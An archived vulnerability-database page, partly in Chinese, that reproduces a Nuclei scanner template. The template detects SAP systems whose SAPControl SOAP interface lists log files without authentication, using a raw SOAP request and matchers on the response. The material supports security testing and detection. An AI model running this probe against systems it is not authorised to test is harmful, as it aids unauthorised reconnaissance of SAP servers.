---
title: 'sap-listlogfiles-disclosure: SAPControl ListLogFiles - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: sap
product: sap
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-listlogfiles-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/IJc7Rzq8SjfJ-ain1ylQe1iwdC-2vpF5h2umpjsTipNZ8qGks1VpWLSxc3sUjPWRMcSF4pNR0CefcjITmoSvGHy026Uk4VsyyN7rXHQf7w
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-listlogfiles-disclosure_28828
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://www.acunetix.com/vulnerabilities/web/sap-management-console-list-logfiles/
- https://www.invicti.com/web-application-vulnerabilities/sap-management-console-list-logfiles
- https://cve.imfht.com/poc_detail/b77ba8049881b16a03ef45ab74fbd3ab6d17ffeb
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
---

# sap-listlogfiles-disclosure: SAPControl ListLogFiles - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IJc7Rzq8SjfJ-ain1ylQe1iwdC-2vpF5h2umpjsTipNZ8qGks1VpWLSxc3sUjPWRMcSF4pNR0CefcjITmoSvGHy026Uk4VsyyN7rXHQf7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：sap
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ListLogFiles web method without authentication.

## PoC

```yaml
id: sap-listlogfiles-disclosure

info:
  name: SAPControl ListLogFiles - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ListLogFiles web method without authentication.
  reference:
    - https://learning.sap.com/courses/technical-implementation-and-operation-i-of-sap-s-4hana-and-sap-business-suite/log-and-trace-information-for-system-start-and-stop
    - https://sapbasisinfo.com/blog/2017/01/20/sapcontrol-command-funtions-for-sap-hana/
    - https://itsiti.com/csmon/
    - https://www.networkintelligence.ai/blogs/sap-security-assessment-methodology-part-2-credential-less-attack-vectors/
  metadata:
    max-request: 1
  tags: misconfig,sap,sapcontrol,soap,log,disclosure

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:ListLogFiles xmlns:ns1="urn:SAPControl"/>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ListLogFilesResponse"

      - type: word
        part: body
        words:
          - "<file>"
          - "<filename>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e9d29f003a870e4b8ee1e21d9c4a934bf57ac634c72d8d1408ae7dd41445839c022100b92314c8578976be4e9c772b36aecc63d0968ee1e00e32a801870fdca1549dfa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-listlogfiles-disclosure-sapcontrol-listlogfiles-disclosure.yaml`](../../pocs/2026/2026_sap-listlogfiles-disclosure-sapcontrol-listlogfiles-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-listlogfiles-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-listlogfiles-disclosure_28828
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://www.acunetix.com/vulnerabilities/web/sap-management-console-list-logfiles/
- https://www.invicti.com/web-application-vulnerabilities/sap-management-console-list-logfiles
- https://cve.imfht.com/poc_detail/b77ba8049881b16a03ef45ab74fbd3ab6d17ffeb
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
